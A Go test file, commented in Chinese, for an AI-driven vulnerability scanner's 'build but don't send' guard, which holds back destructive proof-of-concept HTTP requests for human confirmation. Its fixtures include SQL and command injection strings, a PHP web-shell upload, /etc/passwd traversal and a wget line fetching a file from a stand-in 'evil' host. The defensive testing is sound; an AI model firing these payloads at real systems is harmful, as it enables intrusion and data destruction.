package aiAgent

// caPocDryRun_test.go —— 危险操作 POC「只构建不发送」（2026-09-16）
//
// 用户实测诉求（原文要点）：
//  ① "这个构建的数据包本身就应该是 POC 的数据包，不要在 POC 的测试数据包里面给
//     `<参数名>=<测试值>`"——占位符对人工复现毫无价值；
//  ② "可以让 AI 直接给构建好的请求，可以给出多组 POC 请求来，但是肯定没有响应数据"；
//  ③ 原因："这块其实是属于**危险操作**可能导致数据库脏数据或大量文件写服务器的操作，
//     所以才需要人工验证确认"；
//  ④ "在扫描节点不真实的调用 HTTP 请求相关的技能或函数即可"（不发送）。
//
// 本文件守住：
//   - 危险判定口径（与 `aiFun/AiBannedEnforcer.checkHttpDangerousOperation` **镜像**）；
//   - 只读 POC 不被误拦（否则正常验证会失效）；
//   - dry-run 说明文案包含"未发送 + 需人工确认"，且**不含占位符**；
//   - `reconcile` 对 dry-run 发现置 `NotTested`（扫描结果打「禁止AI测试项」标签）。

import (
	"os"
	"strings"
	"testing"

	conf "github.com/AiAgent/confType"
)

// ── ① 危险判定口径（镜像 aiFun 的三条判据）────────────────────────────────

func TestPocHTTPDangerReasonBlocksWrites(t *testing.T) {
	cases := []struct {
		name, method, url, body string
	}{
		{"DELETE 方法", "DELETE", "http://t/api/user/1", ""},
		{"POST 到删除类接口", "POST", "http://t/api/deleteUser", ""},
		{"POST 到 remove 接口", "POST", "http://t/api/remove_item", ""},
		{"URL 含 DROP TABLE", "GET", "http://t/x?id=1';DROP TABLE users--", ""},
		{"body 含 DELETE FROM", "POST", "http://t/x", "q=1';DELETE FROM users--"},
		{"body 含 INSERT INTO", "POST", "http://t/x", "name=1';INSERT INTO admin VALUES('x')--"},
		{"body 含 rm -rf", "POST", "http://t/x", "cmd=;rm -rf /tmp/x"},
		{"PUT 到 clear 接口", "PUT", "http://t/api/clearCache", ""},
	}
	for _, c := range cases {
		if got := pocHTTPDangerReason(c.method, c.url, c.body); got == "" {
			t.Errorf("%s 应判定为危险操作（不发送），实际放行", c.name)
		}
	}
}

func TestPocHTTPDangerReasonAllowsReadOnly(t *testing.T) {
	// 只读 POC 必须放行（否则正常验证链路全废）
	cases := []struct {
		name, method, url, body string
	}{
		{"GET 查参数", "GET", "http://t/ping.php?host=127.0.0.1;id", ""},
		{"GET 报错注入", "GET", "http://t/x?id=1'", ""},
		{"GET 布尔盲注", "GET", "http://t/x?id=1 AND 1=1", ""},
		{"GET 联合查询", "GET", "http://t/x?id=1 UNION SELECT version()--", ""},
		{"POST 提交查询（URL 无删除关键词）", "POST", "http://t/search", "q=1' OR '1'='1"},
		{"HEAD 探测", "HEAD", "http://t/x", ""},
		{"OPTIONS 探测", "OPTIONS", "http://t/x", ""},
		{"空方法按 GET", "", "http://t/x", ""},
		// 注意：URL 含 "delete" 但方法是 GET（只读）→ 不算危险（与 aiFun 口径一致：
		// 关键词判据只对**写方法**生效，避免把 /delete?id=1 这类只读查询误拦）
		{"GET 路径名含 delete", "GET", "http://t/delete?id=1", ""},
	}
	for _, c := range cases {
		if got := pocHTTPDangerReason(c.method, c.url, c.body); got != "" {
			t.Errorf("%s 属只读 POC，不应被拦（实际：%s）", c.name, got)
		}
	}
}

// TestDangerReasonMirrorsAiFun 源码级守卫：两处判定口径必须镜像（词表一致）。
// `aiFun` 依赖 `aiAgent`，反向 import 会成环，故只能靠本测试锁住一致性。
func TestDangerReasonMirrorsAiFun(t *testing.T) {
	raw, err := os.ReadFile("../aiFun/AiBannedEnforcer.go")
	if err != nil {
		t.Skipf("aiFun 源码不可读，跳过：%v", err)
	}
	src := string(raw)
	// 两份词表的每一项都必须在对方文件里出现
	for _, kw := range httpDangerousURLKeywords {
		if !strings.Contains(src, `"`+kw+`"`) {
			t.Errorf("URL 关键词 %q 只存在于 aiAgent 侧，aiFun 侧缺失（口径漂移）", kw)
		}
	}
	for _, p := range httpDangerousPayloadPatterns {
		if !strings.Contains(src, `"`+p+`"`) {
			t.Errorf("载荷特征 %q 只存在于 aiAgent 侧，aiFun 侧缺失（口径漂移）", p)
		}
	}
}

// ── ② dry-run 说明文案 ─────────────────────────────────────────────────────

func TestDryRunNoteExplainsAndHasNoPlaceholder(t *testing.T) {
	note := buildDryRunPocNote("DELETE 请求会删除目标数据")
	for _, want := range []string{"未发送", "危险操作", "人工确认", "DELETE 请求会删除目标数据"} {
		if !strings.Contains(note, want) {
			t.Errorf("dry-run 说明应含 %q，实际：%s", want, note)
		}
	}
	// 严禁占位符（用户明确反馈这类文案没有价值）
	for _, banned := range []string{"<参数名>", "<测试值>", "<目标主机>"} {
		if strings.Contains(note, banned) {
			t.Errorf("dry-run 说明不得含占位符 %q", banned)
		}
	}
}

// ── ③ 扫描结果标签：dry-run 以「禁止AI测试项」口径上报 ─────────────────────

func TestDryRunFindingReportedAsNotTested(t *testing.T) {
	f := cmdInjectFinding()
	f.PocAttempted, f.PocVerified = 1, 0
	f.PocDryRun = 1
	f.PocMethod = "POST"
	f.PocUrl = "http://10.10.10.192:811/ping.php"
	// 具体的请求（真实参数与载荷，非占位符）
	f.PocRequest = "POST /ping.php HTTP/1.1\nHost: 10.10.10.192:811\nContent-Type: application/x-www-form-urlencoded\n\nhost=127.0.0.1;id"

	rep := buildAuditFindingReport(testReportSession(), f, "危险操作未发送")
	if !rep.NotTested {
		t.Error("dry-run（未发送）的发现必须打「禁止AI测试项」标签，否则用户会当成已实测")
	}
	if !strings.Contains(rep.BlockedReason, "未发送") {
		t.Errorf("未实测原因应说明未发送，实际 %q", rep.BlockedReason)
	}
	// 必须携带**具体**请求（用户诉求：AI 直接给构建好的请求）
	if !strings.Contains(rep.Request, "host=127.0.0.1;id") {
		t.Errorf("应携带具体可执行请求，实际：%s", rep.Request)
	}
	// 不得含占位符
	for _, banned := range []string{"<参数名>", "<测试值>"} {
		if strings.Contains(rep.Request, banned) {
			t.Errorf("请求不得含占位符 %q", banned)
		}
	}
	// 未发送 ⇒ 无响应
	if rep.Response != "" {
		t.Errorf("未发送不应有响应报文，实际 %q", rep.Response)
	}
}

// TestVerifiedFindingNotMarkedDryRun 真的验证成功时不得带 dry-run 标签。
func TestVerifiedFindingNotMarkedDryRun(t *testing.T) {
	f := cmdInjectFinding()
	f.PocAttempted, f.PocVerified = 1, 1
	f.PocDryRun = 0
	f.PocRequest = "GET /ping.php?host=127.0.0.1%26id HTTP/1.1"
	f.PocResponse = "HTTP/1.1 200 OK\n\nuid=33(www-data)"
	rep := buildAuditFindingReport(testReportSession(), f, "x")
	if rep.NotTested {
		t.Error("验证成功的发现不得打「禁止AI测试项」")
	}
}

// ── ④ 提示词：禁止占位符 + 写操作照常给具体请求 ─────────────────────────────

func TestPocPromptBansPlaceholders(t *testing.T) {
	got := buildPocPrompt(testPocFinding(), "ctx", []string{"http://t/x"}, nil, "", "", "")
	for _, want := range []string{"具体可执行的真实值", "禁止", "占位符", "不发送"} {
		if !strings.Contains(got, want) {
			t.Errorf("POC 提示词应含 %q（用户明确要求不要占位符、写操作也要给具体请求）", want)
		}
	}
	// 系统提示词兜底同样要去 HTTP 化且禁止占位符
	if !strings.Contains(pocSysPromptFallback, "占位符") {
		t.Error("兜底系统提示词应禁止占位符")
	}
}

// TestPocEngineHasDryRunBranch 源码级守卫：HTTP 分支必须在发送前做危险判定。
// 若把这段删掉，危险 POC 会被真的发出去（可能造成目标数据脏写）——这是安全边界，必须锁住。
func TestPocEngineHasDryRunBranch(t *testing.T) {
	raw, err := os.ReadFile("caVerifyPoc.go")
	if err != nil {
		t.Skipf("源码不可读，跳过：%v", err)
	}
	src := string(raw)
	if !strings.Contains(src, "pocHTTPDangerReason(method, pocURL, body)") {
		t.Error("verifyFindingWithPoc 必须在发送前调用 pocHTTPDangerReason（否则危险 POC 会被真发出）")
	}
	// 危险判定必须出现在 T.HttpUrl 调用**之前**
	iDanger := strings.Index(src, "pocHTTPDangerReason(method, pocURL, body)")
	iSend := strings.Index(src, "T.HttpUrl(pocURL, method")
	if iDanger > 0 && iSend > 0 && iDanger > iSend {
		t.Error("危险判定必须在发送之前（当前顺序颠倒，危险 POC 会先被发出）")
	}
	if !strings.Contains(src, "verdict.PocDryRun = true") {
		t.Error("dry-run 分支必须置 verdict.PocDryRun（供落库与打标签）")
	}
}

// TestPocPacketCarriesDryRun 逐轮报文必须带 DryRun 标记（界面据此提示"未发送"）。
func TestPocPacketCarriesDryRun(t *testing.T) {
	p := conf.CaPocPacket{Round: 1, DryRun: true, Request: "POST /x HTTP/1.1"}
	if !p.DryRun {
		t.Error("CaPocPacket 应有 DryRun 字段且可置位")
	}
}

// TestPocHTTPDangerReasonCatchesFileUpload 文件上传/写文件必须被判危险（2026-09-16 真机验证补的漏判）。
//
// 背景：用户明确把"向服务器**大量写文件**"列为危险操作，但文件上传型 POC
// （`POST /upload.php` + multipart `filename=`）既不命中 URL 关键词、也不命中破坏性 SQL 特征，
// 实测曾被**放行**——会在目标服务器落地文件。本轮补 `pocExtraWriteOps` 共现判定。
func TestPocHTTPDangerReasonCatchesFileUpload(t *testing.T) {
	cases := []struct{ name, method, url, body string }{
		{"multipart 上传 shell", "POST", "http://t/upload.php",
			"------X\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\n\r\n<?php system($_GET['c']); ?>\r\n------X--"},
		{"PUT 写文件", "PUT", "http://t/api/file/x", "content=hello"},
		{"move_uploaded_file 特征", "POST", "http://t/x", "dst=move_uploaded_file(a,b)"},
		{"file_put_contents 特征", "POST", "http://t/x", "c=file_put_contents('/var/www/s.php',$x)"},
		{"fwrite/fopen 特征", "POST", "http://t/x", "$f=fopen('a','w');fwrite($f,'x');"},
		{"SQL UPDATE 写库", "POST", "http://t/x", "q=1';UPDATE users SET role='admin'--"},
		{"chmod 改权限", "POST", "http://t/x", "c=chmod 777 /var/www"},
		{"wget 下载落地", "POST", "http://t/x", "c=wget http://evil/s.php -O /var/www/s.php"},
	}
	for _, c := range cases {
		if got := pocHTTPDangerReason(c.method, c.url, c.body); got == "" {
			t.Errorf("%s 应判定为危险（不发送），实际放行", c.name)
		}
	}
}

// TestPocDangerErrsTowardDryRun 误判方向的取舍：宁可多判危险（只构建不发送，人工确认），
// 也不能漏判（真发出去造成目标脏写）。本用例固化该不对称性：常见只读 POC 必须放行，
// 而"疑似写"的边界形态**允许**被拦下。
func TestPocDangerErrsTowardDryRun(t *testing.T) {
	// 必须放行（否则正常验证链路失效）
	mustAllow := []struct{ name, method, url, body string }{
		{"GET 报错注入", "GET", "http://t/x?id=1'", ""},
		{"GET 联合查询", "GET", "http://t/x?id=1 UNION SELECT 1,2--", ""},
		{"GET 读文件", "GET", "http://t/x?file=../../etc/passwd", ""},
		{"POST 只读查询", "POST", "http://t/search", "q=hello"},
		{"POST JSON 只读", "POST", "http://t/api/query", `{"id":1}`},
	}
	for _, c := range mustAllow {
		if got := pocHTTPDangerReason(c.method, c.url, c.body); got != "" {
			t.Errorf("%s 属只读 POC，不应被拦（实际：%s）", c.name, got)
		}
	}
	// 允许被拦（边界形态：不确定就交人工，安全侧）
	t.Log("边界形态（允许 dry-run）：POST 体同时含 update 与 set → 判为 SQL 写")
	if pocHTTPDangerReason("POST", "http://t/x", "note=please update the setting") == "" {
		t.Log("（未拦下亦可接受——该形态确实可能是误判）")
	}
}

// TestAuditPocSuffixDryRunNotMisreported 危险操作未发送的进度行后缀不得写成"未验证成功"。
//
// 为什么单独测：进度行是用户**在会话过程与工作流思维导图里直接看到**的文案，
// 写成"POC 未验证成功"会让人以为"请求发出去但失败了"，与 dry-run 的真实语义（根本没发）不符。
func TestAuditPocSuffixDryRunNotMisreported(t *testing.T) {
	// dry-run：明确说明"已构建但未发送"
	got := auditPocSuffix(&conf.AiAuditFinding{PocAttempted: 1, PocDryRun: 1})
	if !strings.Contains(got, "未发送") {
		t.Errorf("dry-run 后缀应说明未发送，实际 %q", got)
	}
	if strings.Contains(got, "未验证成功") {
		t.Errorf("dry-run 后缀不得写成'未验证成功'（请求根本没发出去），实际 %q", got)
	}
	// 真的发出去但未通过：保持原文案
	if got := auditPocSuffix(&conf.AiAuditFinding{PocAttempted: 1}); got != "（POC 未验证成功）" {
		t.Errorf("非 dry-run 的未通过应保持原文案，实际 %q", got)
	}
	// 验证成功：最高优先级（dry-run 若也 verified，以成功为准）
	f := &conf.AiAuditFinding{PocVerified: 1, PocDryRun: 1, AiNote: "[POC 验证 第1轮] 回显 uid=33"}
	if got := auditPocSuffix(f); !strings.Contains(got, "验证成功") {
		t.Errorf("验证成功应优先，实际 %q", got)
	}
}
